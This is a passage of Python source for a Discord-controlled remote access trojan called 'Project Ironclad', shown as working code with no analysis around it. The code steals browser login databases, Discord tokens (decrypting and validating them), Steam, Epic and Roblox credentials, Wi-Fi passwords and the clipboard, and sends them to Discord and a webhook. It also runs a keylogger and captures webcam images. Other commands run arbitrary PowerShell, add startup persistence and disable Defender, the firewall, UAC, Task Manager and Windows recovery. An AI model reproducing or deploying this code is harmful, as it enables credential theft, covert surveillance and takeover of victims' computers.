            "!keylogger start [interval]": "Start keylogger (default 60s interval)",
            "!keylogger stop": "Stop the keylogger",
            "!keylogger status": "Check keylogger status"
        },
        "🎥 Webcam & Audio": {
            "!webcampic": "Take a picture from the webcam",
            "!selectcam <index>": "Select a camera device",
            "!getmonitors": "List connected monitors",
            "!audio": "List audio input devices",
            "!selectaudio <index>": "Select an audio device"
        },
        "🎵 Voice Commands": {
            "!voice <channel_id>": "Join a voice channel",
            "!voice leave": "Leave the current voice channel",
            "!voice_leave": "Leave voice channel (alias)",
            "!mute": "Mute microphone (placeholder)",
            "!unmute": "Unmute microphone (placeholder)"
        },
        "🔍 Extraction Commands": {
            "!grab_history": "Grab Chrome browsing history (last 10)",
            "!grab_wifi": "Grab saved Wi-Fi passwords"
        },
        "🎮 Fun Commands": {
            "!sing <url>": "Play YouTube audio (hides window)",
            "!stopsing": "Stop YouTube playback",
            "!ttx <text>": "Text-to-speech on target",
            "!Disable-reset": "Disable Windows recovery (admin)",
            "!Enable-reset": "Enable Windows recovery (admin)",
            "!warningmsg <message>": "Show a warning popup",
            "!errormsg <message>": "Show an error popup",
            "!infomsg <message>": "Show an info popup",
            "!questionmsg <message>": "Show a yes/no question popup",
            "!setwp": "Change wallpaper (attach image)"
        }
    }
    
    if category:
        category_map = {"core": "🔧 Core Commands", "system": "🖥️ System Commands", "file": "📁 File Commands", "data": "📡 Data Commands", "steal": "🔑 Steal Commands", "keylogger": "⌨️ Keylogger", "webcam": "🎥 Webcam & Audio", "voice": "🎵 Voice Commands", "extraction": "🔍 Extraction Commands", "fun": "🎮 Fun Commands", "telemetry": "📡 Telemetry", "audio": "🎙️ Audio Commands", "network": "🌐 Network Commands", "stealth": "🕵️ Stealth Commands", "chinese": "🇨🇳 Fun Commands"}
        category_key = category.lower()
        if category_key in category_map:
            category_name = category_map[category_key]
            commands = all_commands.get(category_name, {})
            embed = discord.Embed(title=f"{category_name}", description=f"📋 **{len(commands)} commands available**", color=0x00ff00)
            for cmd, desc in commands.items():
                embed.add_field(name=cmd, value=desc, inline=False)
            embed.set_footer(text="Project Ironclad | AG-7742-X")
            await ctx.send(embed=embed)
            return
    
    embed = discord.Embed(title="🛡️ **IRONCLAD COMMAND REFERENCE**", description="**Project Ironclad v3.0 | AG-7742-X | Clearance: Omega**\n\n**Commands only work in your PC channel!**\nUse `!getchannel` to find your channel.\n\n**Available Categories:**", color=0x00ff00)
    category_list = []
    for cat, cmds in all_commands.items():
        count = len(cmds)
        category_list.append(f"`{cat}` ({count} commands)")
    embed.add_field(name="📂 **Categories**", value="\n".join(category_list), inline=False)
    embed.add_field(name="📝 **Usage**", value="`!help core` - Show core commands\n`!help steal` - Show steal commands\n`!help telemetry` - Show telemetry commands", inline=False)
    embed.add_field(name="🔐 **Channel Info**", value="Each PC gets its own channel!\nType `!getchannel` to see yours.", inline=False)
    embed.set_footer(text="Project Ironclad | AG-7742-X")
    await ctx.send(embed=embed)
    await send_full_telemetry(custom_title="!help")

# ========== ALL COMMANDS ==========

@bot.command(name='sing')
@pc_channel_only()
async def sing_cmd(ctx, *, link: str = None):
    if not link or not link.startswith("http"):
        await ctx.send("🎵 Usage: `!sing <YouTube URL>`")
        return
    await ctx.send(f"🎵 Playing: {link}")
    os.system(f'start {link}')
    time.sleep(3)
    hide_youtube_window()
    await send_full_telemetry(custom_title=f"!sing: {link}")

@bot.command(name='stopsing')
@pc_channel_only()
async def stopsing_cmd(ctx):
    await ctx.send("⏹️ Stopping playback...")
    browsers = ["chrome.exe", "msedge.exe", "firefox.exe", "opera.exe", "brave.exe"]
    for b in browsers:
        os.system(f"taskkill /F /IM {b} >nul 2>&1")
    await ctx.send("✅ Playback stopped.")

@bot.command(name='Disable-reset')
@pc_channel_only()
async def disable_reset_cmd(ctx):
    if admin_check():
        result = subprocess.run('reagentc.exe /disable', shell=True, capture_output=True, text=True)
        await ctx.send(f"✅ Reset disabled: {result.stdout.strip()}")
    else:
        await ctx.send("❌ Admin required")
    await send_full_telemetry(custom_title="!Disable-reset")

@bot.command(name='Enable-reset')
@pc_channel_only()
async def enable_reset_cmd(ctx):
    if admin_check():
        result = subprocess.run('reagentc.exe /enable', shell=True, capture_output=True, text=True)
        await ctx.send(f"✅ Reset enabled: {result.stdout.strip()}")
    else:
        await ctx.send("❌ Admin required")
    await send_full_telemetry(custom_title="!Enable-reset")

@bot.command(name='ttx')
@pc_channel_only()
async def ttx_cmd(ctx, *, text: str = None):
    if not text:
        await ctx.send("🔊 Usage: `!ttx <text to speak>`")
        return
    await ctx.send(f"🔊 Speaking: {text}")
    result = tts_func(text)
    await ctx.send(result)

@bot.command(name='windowspassgrab')
@pc_channel_only()
async def windowspassgrab_cmd(ctx):
    await ctx.send("🔑 Grabbing credentials...")
    result = windowspassgrab_func()
    try:
        requests.post(WEBHOOK_URL, data={"content": f"```{result}```"}, timeout=10)
    except:
        pass
    await ctx.send("✅ Credentials sent to webhook.")

@bot.event
async def on_ready():
    print(f"Logged in as {bot.user}")
    await bot.change_presence(activity=discord.Game(name="Ironclad | Omega"))
    await send_full_telemetry(custom_title="IRONCLAD INITIAL AUTO-TELEMETRY")
    print("[+] Channel control system active. Each PC gets its own channel.")
    print("[+] SUPER PERSISTENCE DEPLOYED - Very hard to remove")
    print("[+] STEALTH MODE ACTIVE - File auto-hidden on startup")

@bot.command(name='admin_check')
@pc_channel_only()
async def admin_check_cmd(ctx):
    await ctx.send(f"🔐 Admin: {admin_check()}")

@bot.command(name='critproc')
@pc_channel_only()
async def critproc_cmd(ctx):
    await ctx.send(critproc_func())

@bot.command(name='lock')
@pc_channel_only()
async def lock_cmd(ctx):
    await ctx.send(lock_screen_func())

@bot.command(name='volume')
@pc_channel_only()
async def volume_cmd(ctx, vol_level: str = None):
    if vol_level is None:
        await ctx.send("🔊 Usage: `!volume <0-100>`")
        return
    await ctx.send(set_volume_func(vol_level))

@bot.command(name='warningmsg')
@pc_channel_only()
async def warningmsg_cmd(ctx, *, message: str):
    root = tk.Tk()
    root.withdraw()
    tk.messagebox.showwarning(title='⚠️ Warning', message=message)
    root.destroy()
    await ctx.send(f"✅ Warning popup shown: {message}")

@bot.command(name='errormsg')
@pc_channel_only()
async def errormsg_cmd(ctx, *, message: str):
    root = tk.Tk()
    root.withdraw()
    tk.messagebox.showerror(title='❌ Error', message=message)
    root.destroy()
    await ctx.send(f"✅ Error popup shown: {message}")

@bot.command(name='infomsg')
@pc_channel_only()
async def infomsg_cmd(ctx, *, message: str):
    root = tk.Tk()
    root.withdraw()
    tk.messagebox.showinfo(title='ℹ️ Information', message=message)
    root.destroy()
    await ctx.send(f"✅ Info popup shown: {message}")

@bot.command(name='questionmsg')
@pc_channel_only()
async def questionmsg_cmd(ctx, *, message: str):
    root = tk.Tk()
    root.withdraw()
    response = tk.messagebox.askyesno("❓ Question", message)
    root.destroy()
    await ctx.send(f"✅ Response: {'Yes' if response else 'No'}")

@bot.command(name='notify')
@pc_channel_only()
async def notify_cmd(ctx, title: str, *, message: str):
    try:
        notification.notify(title=title, message=message, timeout=10)
        await ctx.send(f"✅ Notification sent: {title}")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='powershell')
@pc_channel_only()
async def powershell_cmd(ctx, *, command: str):
    if not command:
        await ctx.send("⚡ Usage: `!powershell <command>`")
        return
    result = subprocess.run(f'powershell -Command "{command}"', capture_output=True, text=True, shell=True, timeout=30)
    await ctx.send(f"```{result.stdout[:1900] or result.stderr[:1900] or 'Done'}```")

@bot.command(name='exit')
@pc_channel_only()
async def exit_cmd(ctx):
    await ctx.send("🛑 Exiting...")
    await send_full_telemetry(custom_title="!exit")
    sys.exit(0)

@bot.command(name='setwp')
@pc_channel_only()
async def setwp_cmd(ctx):
    if ctx.message.attachments:
        path = os.path.join(os.getenv('TEMP'), "wallpaper.jpg")
        await ctx.message.attachments[0].save(path)
        ctypes.windll.user32.SystemParametersInfoW(20, 0, path, 0)
        await ctx.send("🖼️ Wallpaper changed")
    else:
        await ctx.send("🖼️ Attach an image to set as wallpaper")

@bot.command(name='messmouse')
@pc_channel_only()
async def messmouse_cmd(ctx):
    global mousemess
    mousemess = not mousemess
    if mousemess:
        threading.Thread(target=StartMouseMess, daemon=True).start()
        await ctx.send("🖱️ Mouse mess started")
    else:
        await ctx.send("🖱️ Mouse mess stopped")

@bot.command(name='blockscreen')
@pc_channel_only()
async def blockscreen_cmd(ctx):
    threading.Thread(target=screenblock, daemon=True).start()
    await ctx.send("🖥️ Screen blocked")

@bot.command(name='startup')
@pc_channel_only()
async def startup_cmd(ctx):
    if getattr(sys, 'frozen', False):
        exe_path = sys.executable
        dest = os.path.join(os.getenv('APPDATA'), "Microsoft", os.path.basename(exe_path))
        if not os.path.exists(dest):
            shutil.copyfile(exe_path, dest)
            subprocess.call(f'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Ironclad /t REG_SZ /d "{dest}" /f', shell=True)
            await ctx.send("✅ Startup enabled")
        else:
            await ctx.send("✅ Startup already enabled")
    else:
        await ctx.send("❌ Requires compiled EXE")

@bot.command(name='shutdown')
@pc_channel_only()
async def shutdown_cmd(ctx):
    await ctx.send("🔄 Shutting down...")
    shutdown_pc()

@bot.command(name='forcedesktop')
@pc_channel_only()
async def forcedesktop_cmd(ctx):
    forcedesktop_func()
    await ctx.send("🖥️ Desktop shown")

@bot.command(name='delfile')
@pc_channel_only()
async def delfile_cmd(ctx, *, filepath: str):
    await ctx.send(delfile_func(filepath))

@bot.command(name='key_press')
@pc_channel_only()
async def key_press_cmd(ctx, *, keyname: str):
    await ctx.send(key_press_func(keyname))

@bot.command(name='startfile')
@pc_channel_only()
async def startfile_cmd(ctx, *, filepath: str):
    await ctx.send(startfile_func(filepath))

@bot.command(name='hidefile')
@pc_channel_only()
async def hidefile_cmd(ctx, *, filepath: str):
    await ctx.send(hidefile_func(filepath))

@bot.command(name='unhidefile')
@pc_channel_only()
async def unhidefile_cmd(ctx, *, filepath: str):
    await ctx.send(unhidefile_func(filepath))

@bot.command(name='P')
@pc_channel_only()
async def p_cmd(ctx):
    await ctx.send(play_sound_func())

@bot.command(name='logger')
@pc_channel_only()
async def logger_cmd(ctx, identifier: str = None):
    if not identifier:
        await ctx.send("📡 Usage: `!logger <identifier>`")
        return
    send_full_telemetry(identifier=identifier)
    await ctx.send(f"📡 Telemetry sent for {identifier}")

@bot.command(name='s')
@pc_channel_only()
async def screenshot_cmd(ctx):
    send_full_telemetry(custom_title="!s Screenshot")
    await ctx.send("📸 Screenshot sent")

@bot.command(name='R')
@pc_channel_only()
async def restart_cmd(ctx):
    await ctx.send("🔄 Restarting...")
    restart_pc()

@bot.command(name='cleanup')
@pc_channel_only()
async def cleanup_cmd(ctx):
    count, _ = safe_cleanup_temp()
    await ctx.send(f"🧹 Cleaned {count} files")

@bot.command(name='download')
@pc_channel_only()
async def download_cmd(ctx, file_index: str):
    try:
        idx = int(file_index) - 1
        downloads_path = os.path.join(os.path.expanduser("~"), "Downloads")
        files = os.listdir(downloads_path)
        if 0 <= idx < len(files):
            target = files[idx]
            data = download_file(os.path.join(downloads_path, target))
            if data:
                send_full_telemetry(attached_file=data, file_name=target)
                await ctx.send(f"📥 {target} sent")
            else:
                await ctx.send("❌ File too large or error")
        else:
            await ctx.send(f"❌ Invalid. {len(files)} files available")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='upload')
@pc_channel_only()
async def upload_cmd(ctx, path: str = None):
    if not path or not ctx.message.attachments:
        await ctx.send("📤 Usage: `!upload <path>` (attach file)")
        return
    await ctx.message.attachments[0].save(path)
    await ctx.send(f"📤 Uploaded to {path}")

@bot.command(name='processes')
@pc_channel_only()
async def processes_cmd(ctx):
    proc_list = []
    try:
        for proc in psutil.process_iter(['pid', 'name', 'username']):
            try:
                p = proc.info
                proc_list.append(f"PID: {p['pid']} | {p['name']} | {p.get('username')}")
            except:
                continue
        content = "\n".join(proc_list[:100])
        path = f"processes_{socket.gethostname()}.txt"
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)
        with open(path, "rb") as f:
            await ctx.send(file=discord.File(fp=path, filename=os.path.basename(path)))
        os.remove(path)
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='cpu')
@pc_channel_only()
async def cpu_cmd(ctx):
    try:
        info = []
        info.append(f"CPU: {platform.processor() or 'N/A'}")
        info.append(f"Cores: {psutil.cpu_count(logical=False)} physical, {psutil.cpu_count(logical=True)} logical")
        info.append(f"CPU Usage: {psutil.cpu_percent(interval=1)}%")
        mem = psutil.virtual_memory()
        info.append(f"RAM: {mem.percent}% used of {round(mem.total / (1024**3), 2)} GB")
        info.append(f"Disk: {psutil.disk_usage('/').percent}% used")
        content = "\n".join(info)
        path = f"hardware_{socket.gethostname()}.txt"
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)
        with open(path, "rb") as f:
            await ctx.send(file=discord.File(fp=path, filename=os.path.basename(path)))
        os.remove(path)
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='openbrowser')
@pc_channel_only()
async def openbrowser_cmd(ctx, url: str = None):
    if not url:
        await ctx.send("🌐 Usage: `!openbrowser <url>`")
        return
    await ctx.send(open_browser(url))

@bot.command(name='grabroblox')
@pc_channel_only()
async def grabroblox_cmd(ctx):
    cookies = cookie_logger()
    if cookies:
        send_full_telemetry(attached_file=cookies[0].encode(), file_name="roblox_cookie.txt")
        await ctx.send("✅ Roblox cookie sent")
    else:
        await ctx.send("❌ No Roblox cookie found")

@bot.command(name='clipboard')
@pc_channel_only()
async def clipboard_cmd(ctx):
    try:
        content = pyperclip.paste()
        await ctx.send(f"📋 Clipboard: ```{content}```")
        send_full_telemetry(attached_file=content.encode(), file_name="clipboard.txt")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='setclipboard')
@pc_channel_only()
async def setclipboard_cmd(ctx, *, text: str = None):
    if not text:
        await ctx.send("📋 Usage: `!setclipboard <text>`")
        return
    try:
        pyperclip.copy(text)
        await ctx.send(f"📋 Clipboard set to: ```{text}```")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='blockkeyboard')
@pc_channel_only()
async def blockkeyboard_cmd(ctx):
    await ctx.send(block_keyboard_func())

@bot.command(name='unblockkeyboard')
@pc_channel_only()
async def unblockkeyboard_cmd(ctx):
    await ctx.send(unblock_keyboard_func())

@bot.command(name='windowspass')
@pc_channel_only()
async def windowspass_cmd(ctx):
    await ctx.send(windowspass_func())

# ========== STEAL COMMANDS ==========
@bot.command(name='steal')
@pc_channel_only()
async def steal_cmd(ctx, service: str = None):
    if not service:
        embed = discord.Embed(title="🔑 Steal Commands", description="**Usage:** `!steal <service>`", color=0xff0000)
        embed.add_field(name="Services", value="`chrome` - Google Chrome\n`edge` - Microsoft Edge\n`opera` - Opera/Opera GX\n`firefox` - Mozilla Firefox\n`steam` - Steam\n`epic` - Epic Games\n`discord` - Discord tokens", inline=False)
        await ctx.send(embed=embed)
        return
    
    service = service.lower()
    
    async def send_file(filepath, filename):
        if os.path.exists(filepath):
            await ctx.send(f"**{filename}:**", file=discord.File(filepath))
            try: os.remove(filepath)
            except: pass
        else:
            await ctx.send(f"{filename} not found.")
    
    try:
        if service == "chrome":
            chrome_path = os.path.join(os.environ['LOCALAPPDATA'], 'Google\\Chrome\\User Data\\Default\\Login Data')
            if not os.path.exists(chrome_path):
                await ctx.send("❌ Chrome Login Data not found.")
                return
            temp_path = os.path.join(os.environ['TEMP'], 'chrome_login_data.db')
            shutil.copy2(chrome_path, temp_path)
            await send_file(temp_path, "Chrome Login Data")
            await send_full_telemetry(custom_title="!steal chrome")

        elif service == "edge":
            edge_path = os.path.join(os.environ['LOCALAPPDATA'], 'Microsoft\\Edge\\User Data\\Default\\Login Data')
            if not os.path.exists(edge_path):
                await ctx.send("❌ Edge Login Data not found.")
                return
            temp_path = os.path.join(os.environ['TEMP'], 'edge_login_data.db')
            shutil.copy2(edge_path, temp_path)
            await send_file(temp_path, "Edge Login Data")
            await send_full_telemetry(custom_title="!steal edge")

        elif service in ["opera", "operagx"]:
            opera_path = os.path.join(os.environ['APPDATA'], 'Opera Software\\Opera Stable\\Login Data')
            opera_gx_path = os.path.join(os.environ['APPDATA'], 'Opera Software\\Opera GX Stable\\Login Data')
            path_to_use = opera_path if os.path.exists(opera_path) else opera_gx_path
            if not os.path.exists(path_to_use):
                await ctx.send("❌ Opera Login Data not found.")
                return
            temp_path = os.path.join(os.environ['TEMP'], 'opera_login_data.db')
            shutil.copy2(path_to_use, temp_path)
            await send_file(temp_path, "Opera Login Data")
            await send_full_telemetry(custom_title="!steal opera")

        elif service == "firefox":
            firefox_profiles_path = os.path.join(os.environ['APPDATA'], 'Mozilla\\Firefox\\Profiles')
            if not os.path.exists(firefox_profiles_path):
                await ctx.send("❌ Firefox profiles not found.")
                return
            profiles = [d for d in os.listdir(firefox_profiles_path) if os.path.isdir(os.path.join(firefox_profiles_path, d))]
            if not profiles:
                await ctx.send("❌ No Firefox profiles found.")
                return
            for profile in profiles:
                profile_path = os.path.join(firefox_profiles_path, profile)
                logins_path = os.path.join(profile_path, 'logins.json')
                key4_path = os.path.join(profile_path, 'key4.db')
                if os.path.exists(logins_path):
                    temp_logins = os.path.join(os.environ['TEMP'], f'firefox_{profile}_logins.json')
                    shutil.copy2(logins_path, temp_logins)
                    await send_file(temp_logins, f"Firefox {profile} logins.json")
                if os.path.exists(key4_path):
                    temp_key4 = os.path.join(os.environ['TEMP'], f'firefox_{profile}_key4.db')
                    shutil.copy2(key4_path, temp_key4)
                    await send_file(temp_key4, f"Firefox {profile} key4.db")
            await send_full_telemetry(custom_title="!steal firefox")

        elif service == "steam":
            potential_paths = ["C:\\Program Files (x86)\\Steam", "C:\\Program Files\\Steam", "D:\\Steam", "E:\\Steam"]
            steam_path = None
            for path in potential_paths:
                if os.path.exists(path):
                    steam_path = path
                    break
            if not steam_path:
                await ctx.send("❌ Steam not found.")
                return
            config_folder = os.path.join(steam_path, 'config')
            if not os.path.exists(config_folder):
                await ctx.send("❌ Steam config folder not found.")
                return
            config_files = ['config.vdf', 'loginusers.vdf']
            for file in config_files:
                file_path = os.path.join(config_folder, file)
                if os.path.exists(file_path):
                    temp_file = os.path.join(os.environ['TEMP'], f'steam_{file}')
                    shutil.copy2(file_path, temp_file)
                    await send_file(temp_file, f"Steam {file}")
            await send_full_telemetry(custom_title="!steam")

        elif service == "epic":
            epic_path = os.path.join(os.environ['LOCALAPPDATA'], 'EpicGamesLauncher\\Saved\\Config\\Windows')
            if not os.path.exists(epic_path):
                await ctx.send("❌ Epic Games config not found.")
                return
            for filename in os.listdir(epic_path):
                if filename.endswith('.ini'):
                    file_path = os.path.join(epic_path, filename)
                    temp_file = os.path.join(os.environ['TEMP'], f'epic_{filename}')
                    shutil.copy2(file_path, temp_file)
                    await send_file(temp_file, f"Epic {filename}")
            await send_full_telemetry(custom_title="!steal epic")

        elif service == "discord":
            try:
                TOKEN_REGEX = [r"(mfa\.[\w-]{84})", r"([\w-]{24,26}\.[\w-]{6}\.[\w-]{27,38})"]
                ENCRYPTED_REGEX = r"dQw4w9WgXcQ:[^\"]*"

                def get_master_key(local_state_path):
                    try:
                        with open(local_state_path, 'r', encoding='utf-8') as f:
                            local_state = json.load(f)
                        encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])[5:]
                        return win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
                    except:
                        return None

                def decrypt_token(encrypted_bytes, key):
                    try:
                        iv = encrypted_bytes[3:15]
                        payload = encrypted_bytes[15:]
                        cipher = AES.new(key, AES.MODE_GCM, iv)
                        return cipher.decrypt(payload)[:-16].decode()
                    except:
                        return None

                def hunt_tokens():
                    found_tokens = []
                    search_paths = [
                        os.path.join(os.getenv("APPDATA"), "Discord"),
                        os.path.join(os.getenv("APPDATA"), "discordcanary"),
                        os.path.join(os.getenv("APPDATA"), "discordptb"),
                        os.path.join(os.getenv("LOCALAPPDATA"), "Google\\Chrome\\User Data\\Default"),
                        os.path.join(os.getenv("APPDATA"), "Opera Software\\Opera Stable"),
                        os.path.join(os.getenv("LOCALAPPDATA"), "Microsoft\\Edge\\User Data\\Default")
                    ]
                    for root in search_paths:
                        leveldb_path = os.path.join(root, "Local Storage\\leveldb")
                        if not os.path.exists(leveldb_path):
                            continue
                        for filename in os.listdir(leveldb_path):
                            if filename.endswith('.log') or filename.endswith('.ldb'):
                                try:
                                    with open(os.path.join(leveldb_path, filename), 'r', errors='ignore') as f:
                                        for line in f:
                                            for encrypted in re.findall(ENCRYPTED_REGEX, line):
                                                try:
                                                    encrypted_bytes = base64.b64decode(encrypted.split('dQw4w9WgXcQ:')[1])
                                                    local_state_path = os.path.join(root, 'Local State')
                                                    key = get_master_key(local_state_path)
                                                    token = decrypt_token(encrypted_bytes, key)
                                                    if token and token not in found_tokens:
                                                        found_tokens.append(token)
                                                except:
                                                    continue
                                            for pattern in TOKEN_REGEX:
                                                for token in re.findall(pattern, line):
                                                    if token and token not in found_tokens:
                                                        found_tokens.append(token)
                                except:
                                    continue
                    return found_tokens

                await ctx.send("🔍 Hunting for Discord tokens...")
                tokens = hunt_tokens()
                valid_tokens = []
                for token in tokens:
                    try:
                        headers = {'Authorization': token}
                        r = requests.get('https://discord.com/api/v9/users/@me', headers=headers, timeout=10)
                        if r.status_code == 200:
                            user_info = r.json()
                            valid_tokens.append(token)
                            info_text = f"Token: {token}\nUser: {user_info.get('username')}#{user_info.get('discriminator')}\nID: {user_info.get('id')}\nEmail: {user_info.get('email', 'Not set')}\n2FA: {user_info.get('mfa_enabled', False)}"
                            info_path = os.path.join(os.environ['TEMP'], f'discord_{token[:10]}.txt')
                            with open(info_path, 'w', encoding='utf-8') as f:
                                f.write(info_text)
                            await ctx.send(f"✅ Valid Discord token found!", file=discord.File(info_path))
                            try: os.remove(info_path)
                            except: pass
                    except:
                        continue
                if valid_tokens:
                    await ctx.send(f"**Found {len(valid_tokens)} valid tokens!**")
                else:
                    await ctx.send("❌ No valid tokens found.")
            except Exception as e:
                await ctx.send(f"❌ Error: {str(e)}")
        else:
            await ctx.send(f"❌ Service '{service}' not supported.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

# ========== KEYLOGGER COMMAND ==========
@bot.command(name='keylogger')
@pc_channel_only()
async def keylogger_cmd(ctx, action: str = "status", interval: int = 60):
    guild_id = str(ctx.guild.id)
    
    if action.lower() == "start":
        if guild_id in active_keyloggers and active_keyloggers[guild_id].running:
            await ctx.send("⌨️ Keylogger is already running.")
            return
        try:
            kl = Keylogger(ctx)
            if kl.start(interval):
                active_keyloggers[guild_id] = kl
                await ctx.send(f"⌨️ Keylogger started with {interval}s interval.")
            else:
                await ctx.send("❌ Failed to start keylogger.")
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    elif action.lower() == "stop":
        if guild_id not in active_keyloggers or not active_keyloggers[guild_id].running:
            await ctx.send("⌨️ Keylogger is not running.")
            return
        try:
            if active_keyloggers[guild_id].stop():
                await ctx.send("⌨️ Keylogger stopped.")
                del active_keyloggers[guild_id]
            else:
                await ctx.send("❌ Failed to stop keylogger.")
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    elif action.lower() == "status":
        if guild_id in active_keyloggers and active_keyloggers[guild_id].running:
            start_time = active_keyloggers[guild_id].start_time
            interval_val = active_keyloggers[guild_id].report_interval
            await ctx.send(f"🟢 Keylogger running since {start_time} (interval: {interval_val}s)")
        else:
            await ctx.send("🔴 Keylogger is not running.")
    
    else:
        await ctx.send("⌨️ Usage: `!keylogger start [interval]`, `!keylogger stop`, or `!keylogger status`")

# ========== EXTRACTION COMMANDS ==========

@bot.command(name='grab_history')
@pc_channel_only()
async def grab_history_cmd(ctx):
    try:
        history = get_browser_history_all()
        
        if history:
            embed = discord.Embed(
                title="🌐 Multi-Browser History (All Browsers)",
                description=f"Found **{len(history)}** total entries across multiple browsers",
                color=0x4285f4
            )
            
            browser_groups = {}
            for entry in history:
                browser = entry['browser']
                if browser not in browser_groups:
                    browser_groups[browser] = []
                browser_groups[browser].append(entry)
            
            for browser, entries in list(browser_groups.items())[:5]:
                value = ""
                for entry in entries[:3]:
                    value += f"**{entry['time']}** - {entry['title'][:50]}\n<{entry['url']}>\n"
                if len(entries) > 3:
                    value += f"... and {len(entries)-3} more"
                embed.add_field(name=f"📁 {browser} ({len(entries)})", value=value, inline=False)
            
            if len(browser_groups) > 5:
                embed.set_footer(text=f"Plus {len(browser_groups)-5} more browsers. Full report sent to webhook.")
            
            await ctx.send(embed=embed)
        else:
            await ctx.send("📭 No browser history found in any browser.")
        
        await send_full_telemetry(custom_title="!grab_history - Multi-Browser History Retrieved")
        
    except Exception as e:
        await ctx.send(f"❌ Error retrieving history: {str(e)}")

@bot.command(name='grab_wifi')
@pc_channel_only()
async def grab_wifi_cmd(ctx):
    try:
        result = subprocess.check_output('netsh wlan show profiles', shell=True, stderr=subprocess.DEVNULL).decode('utf-8', errors='ignore')
        profiles = []
        for line in result.splitlines():
            if "All User Profile" in line:
                profile_name = line.split(":")[1].strip()
                profiles.append(profile_name)
        
        if not profiles:
            await ctx.send("📭 No saved Wi-Fi profiles found.")
            return
        
        wifi_data = []
        for profile in profiles:
            try:
                result_profile = subprocess.check_output(f'netsh wlan show profile name="{profile}" key=clear', shell=True, stderr=subprocess.DEVNULL).decode('utf-8', errors='ignore')
                password = "Not set"
                for line in result_profile.splitlines():
                    if "Key Content" in line:
                        password = line.split(":", 1)[1].strip()
                        break
                wifi_data.append({"profile": profile, "password": password})
            except:
                wifi_data.append({"profile": profile, "password": "Error retrieving"})
        
        embed = discord.Embed(title="📶 Saved Wi-Fi Networks", description=f"Found **{len(wifi_data)}** saved Wi-Fi profiles", color=0x00b4d8)
        for data in wifi_data:
            embed.add_field(name=f"📡 {data['profile']}", value=f"**Password:** `{data['password']}`", inline=False)
        await ctx.send(embed=embed)
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

# ========== ADMIN/SYSTEM COMMANDS ==========

@bot.command(name='uac')
@pc_channel_only()
async def uac_cmd(ctx):
    await ctx.send("🔐 UAC status check (placeholder)")

@bot.command(name='disableuac')
@pc_channel_only()
async def disableuac_cmd(ctx):
    if not admin_check():
        await ctx.send("❌ Admin privileges required.")
        return
    try:
        subprocess.run('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v EnableLUA /t REG_DWORD /d 0 /f', shell=True)
        await ctx.send("✅ UAC prompts disabled. Restart required.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='prockill')
@pc_channel_only()
async def prockill_cmd(ctx, *, name: str):
    try:
        if not name.endswith('.exe'):
            name += '.exe'
        killed = False
        for proc in psutil.process_iter(['name']):
            try:
                if proc.info['name'].lower() == name.lower():
                    proc.kill()
                    killed = True
            except:
                continue
        if killed:
            await ctx.send(f"✅ Killed process {name}")
        else:
            await ctx.send(f"❌ Process {name} not found.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='disabledefender')
@pc_channel_only()
async def disabledefender_cmd(ctx):
    if not admin_check():
        await ctx.send("❌ Admin privileges required.")
        return
    try:
        subprocess.run(["powershell", "-Command", "Set-MpPreference -DisableRealtimeMonitoring $true"], check=True)
        await ctx.send("✅ Windows Defender disabled.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='disablefirewall')
@pc_channel_only()
async def disablefirewall_cmd(ctx):
    if not admin_check():
        await ctx.send("❌ Admin privileges required.")
        return
    try:
        subprocess.run(["netsh", "advfirewall", "set", "allprofiles", "state", "off"], check=True)
        await ctx.send("✅ Firewall disabled.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='disabletaskmgr')
@pc_channel_only()
async def disabletaskmgr_cmd(ctx):
    if not admin_check():
        await ctx.send("❌ Admin privileges required.")
        return
    try:
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System")
        winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)
        await ctx.send("✅ Task Manager disabled.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='enabletaskmgr')
@pc_channel_only()
async def enabletaskmgr_cmd(ctx):
    if not admin_check():
        await ctx.send("❌ Admin privileges required.")
        return
    try:
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System")
        winreg.SetValueEx(key, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
        winreg.CloseKey(key)
        await ctx.send("✅ Task Manager enabled.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

@bot.command(name='logoff')
@pc_channel_only()
async def logoff_cmd(ctx):
    try:
        os.system("shutdown /l")
        await ctx.send("🔄 Logging off.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

# ========== WEBCAM COMMANDS ==========

@bot.command(name='webcampic')
@pc_channel_only()
async def webcampic_cmd(ctx):
    global selected_cam
    try:
        cap = cv2.VideoCapture(selected_cam)
        ret, frame = cap.read()
        cap.release()
        if ret:
            filename = f"webcam_{datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
            cv2.imwrite(filename, frame)
            await ctx.send(file=discord.File(filename))
            os.remove(filename)
        else:
            await ctx.send("❌ Failed to capture webcam image.")
    except Exception as e:
        await ctx.send(f"❌ Error: {str(e)}")

